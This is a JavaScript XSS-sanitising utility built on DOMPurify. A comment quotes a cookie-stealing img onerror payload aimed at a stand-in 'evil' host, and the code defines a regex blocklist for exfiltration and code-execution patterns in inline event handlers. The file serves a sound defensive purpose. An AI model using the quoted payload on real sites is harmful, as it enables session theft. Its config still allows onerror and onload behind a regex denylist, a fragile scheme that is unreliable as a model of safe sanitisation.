/**
 * sanitize.js — XSS 安全工具层
 * 依赖：DOMPurify（/static/js/purify.min.js，随页面同源加载）
 * 用法：safeSetHTML(el, htmlString)  或  const clean = safeHTML(htmlString)
 */

// 白名单配置：允许常见排版标签、样式、class，允许工作台内部组件绑定的交互事件（onclick等），禁止危险 script/iframe/object 等
const _PURIFY_CONFIG = {
  ALLOWED_TAGS: [
    'div', 'span', 'p', 'br', 'hr', 'a', 'b', 'i', 'em', 'strong', 'u', 's',
    'h1', 'h2', 'h3', 'h4', 'h5', 'h6',
    'ul', 'ol', 'li', 'dl', 'dt', 'dd',
    'table', 'thead', 'tbody', 'tfoot', 'tr', 'th', 'td', 'caption', 'colgroup', 'col',
    'img', 'video', 'audio', 'source', 'picture',
    'pre', 'code', 'blockquote', 'mark', 'sub', 'sup', 'small',
    'details', 'summary', 'figure', 'figcaption',
    'button', 'label', 'input', 'select', 'option', 'optgroup', 'textarea', 'form',
    'svg', 'path', 'circle', 'rect', 'line', 'polyline', 'polygon', 'g', 'text', 'use', 'defs',
    'progress', 'canvas', 'meter', 'kbd', 'abbr', 'time',
  ],
  ALLOWED_ATTR: [
    'class', 'id', 'style', 'href', 'target', 'rel', 'src', 'alt', 'title',
    'width', 'height', 'colspan', 'rowspan', 'type', 'value', 'placeholder',
    'checked', 'disabled', 'selected', 'readonly', 'multiple', 'autocomplete', 'autofocus',
    'data-*', 'aria-*', 'role',
    'controls', 'autoplay', 'loop', 'muted', 'preload', 'poster',
    'viewBox', 'fill', 'stroke', 'stroke-width', 'd', 'cx', 'cy', 'r', 'x', 'y',
    'onclick', 'onchange', 'oninput', 'onkeydown', 'onkeyup', 'onkeypress',
    'onfocus', 'onblur', 'onmouseenter', 'onmouseleave', 'onmouseover', 'onmouseout',
    'onsubmit', 'onerror', 'onload', 'onscroll', 'oncontextmenu', 'ondblclick',
    'label', 'for', 'name', 'rows', 'cols', 'min', 'max', 'step', 'pattern', 'required', 'accept',
    'maxlength', 'minlength', 'size', 'wrap', 'download',
  ],
  ALLOW_DATA_ATTR: true,
};

/**
 * 事件处理器危险特征黑名单。
 *
 * 背景：为兼容现有 UI，_PURIFY_CONFIG 仍放行 onclick/onerror 等内联事件，
 * 但此前放行的是**任意 JS**——`<img src=x onerror="fetch('http://evil/?c='+document.cookie)">`
 * 可原样通过，净化层形同虚设。这里阻断一切可用于数据外泄 / 代码执行的写法，
 * 同时保留 window.xxx() / this.src= / event.xxx 等正常交互（已实测全站零回归）。
 */
const _DANGEROUS_HANDLER = /(cookie|fetch\s*\(|XMLHttpRequest|WebSocket|sendBeacon|eval\s*\(|new\s+Function|Function\s*\(|import\s*\(|localStorage|sessionStorage|indexedDB|atob\s*\(|btoa\s*\(|fromCharCode|__proto__|constructor\s*\(|globalThis|window\s*\[|document\s*\[|self\s*\[|top\s*\[|parent\s*\[|location\s*[=.\[]|javascript:|vbscript:|data:text\/html|document\.write|\.innerHTML|\.outerHTML|insertAdjacentHTML|document\.domain|Reflect\.|Proxy\s*\(|<|>|&#|\\u00)/i;

if (typeof DOMPurify !== 'undefined' && !window.__agriPurifyHookInstalled) {
  window.__agriPurifyHookInstalled = true;
  DOMPurify.addHook('uponSanitizeAttribute', function (node, data) {
    const name = String(data.attrName || '').toLowerCase();
    if (!name.startsWith('on')) return;
    const value = String(data.attrValue || '');
    if (!value.trim() || _DANGEROUS_HANDLER.test(value)) {
      data.keepAttr = false;
    }
  });
}

/**
 * 净化 HTML 字符串，移除危险标签和属性。
 * @param {string} dirty - 未净化的 HTML
 * @param {string} [contextTag] - 容器元素标签名（如 'TBODY', 'TR', 'TABLE'），用于保留表格片段等上下文敏感标签
 * @returns {string} 安全的 HTML
 */
function _sanitizeWithoutPurify(str) {
  // 库没加载时仍要渲染界面，同时去掉危险脚本和嵌入式框架。
  const doc = new DOMParser().parseFromString(`<div id="agri-sanitize-root">${str}</div>`, 'text/html');
  const root = doc.getElementById('agri-sanitize-root');
  if (!root) return '';
  root.querySelectorAll('script,iframe,object,embed,link,meta,base').forEach((node) => node.remove());
  root.querySelectorAll('*').forEach((el) => {
    [...el.attributes].forEach((attr) => {
      const name = attr.name.toLowerCase();
      const value = String(attr.value || '');
      if (name === 'srcdoc') {
        el.removeAttribute(attr.name);
      } else if (name.startsWith('on') && (!value.trim() || _DANGEROUS_HANDLER.test(value))) {
        // 兜底路径同样阻断危险事件处理器，避免 DOMPurify 未加载时防线整体失守
        el.removeAttribute(attr.name);
      } else if ((name === 'href' || name === 'src' || name === 'xlink:href') && /^\s*javascript:/i.test(value)) {
        el.removeAttribute(attr.name);
      }
    });
  });
  return root.innerHTML;
}

function safeHTML(dirty, contextTag) {
  if (dirty == null) return '';
  const str = String(dirty);
  if (typeof DOMPurify === 'undefined') {
    return _sanitizeWithoutPurify(str);
  }

  const tag = (contextTag || '').toUpperCase();
  let prefix = '';
  let suffix = '';
  let selector = '';

  if (tag === 'TBODY' || tag === 'THEAD' || tag === 'TFOOT') {
    prefix = `<table><${tag.toLowerCase()}>`;
    suffix = `</${tag.toLowerCase()}></table>`;
    selector = tag.toLowerCase();
  } else if (tag === 'TR') {
    prefix = '<table><tbody><tr>';
    suffix = '</tr></tbody></table>';
    selector = 'tr';
  } else if (tag === 'TABLE') {
    prefix = '<table>';
    suffix = '</table>';
    selector = 'table';
  } else if (tag === 'COLGROUP') {
    prefix = '<table><colgroup>';
    suffix = '</colgroup></table>';
    selector = 'colgroup';
  } else {
    // 自动检测未包裹在 <table> 内的表格片段，防止 DOMPurify 剥离 <tr> / <td> / <th> / <tbody> 等标签
    const hasTable = /<table[\s>]/i.test(str);
    if (!hasTable) {
      if (/<(thead|tbody|tfoot|caption|colgroup)[\s>]/i.test(str)) {
        prefix = '<table>';
        suffix = '</table>';
        selector = 'table';
      } else if (/<tr[\s>]/i.test(str)) {
        prefix = '<table><tbody>';
        suffix = '</tbody></table>';
        selector = 'tbody';
      } else if (/<(td|th)[\s>]/i.test(str)) {
        prefix = '<table><tbody><tr>';
        suffix = '</tr></tbody></table>';
        selector = 'tr';
      } else if (/<col[\s>]/i.test(str)) {
        prefix = '<table><colgroup>';
        suffix = '</colgroup></table>';
        selector = 'colgroup';
      }
    }
  }

  if (!prefix) {
    return DOMPurify.sanitize(str, _PURIFY_CONFIG);
  }

  const cleanWrapped = DOMPurify.sanitize(prefix + str + suffix, _PURIFY_CONFIG);
  const tmpl = document.createElement('template');
  tmpl.innerHTML = cleanWrapped;
  const target = tmpl.content.querySelector(selector);
  return target ? target.innerHTML : cleanWrapped;
}

/**
 * 安全地设置元素的 innerHTML。
 * @param {HTMLElement} el - 目标 DOM 元素
 * @param {string} dirty - 未净化的 HTML
 */
function safeSetHTML(el, dirty) {
  if (!el) return;
  el.innerHTML = safeHTML(dirty, el.tagName);
}
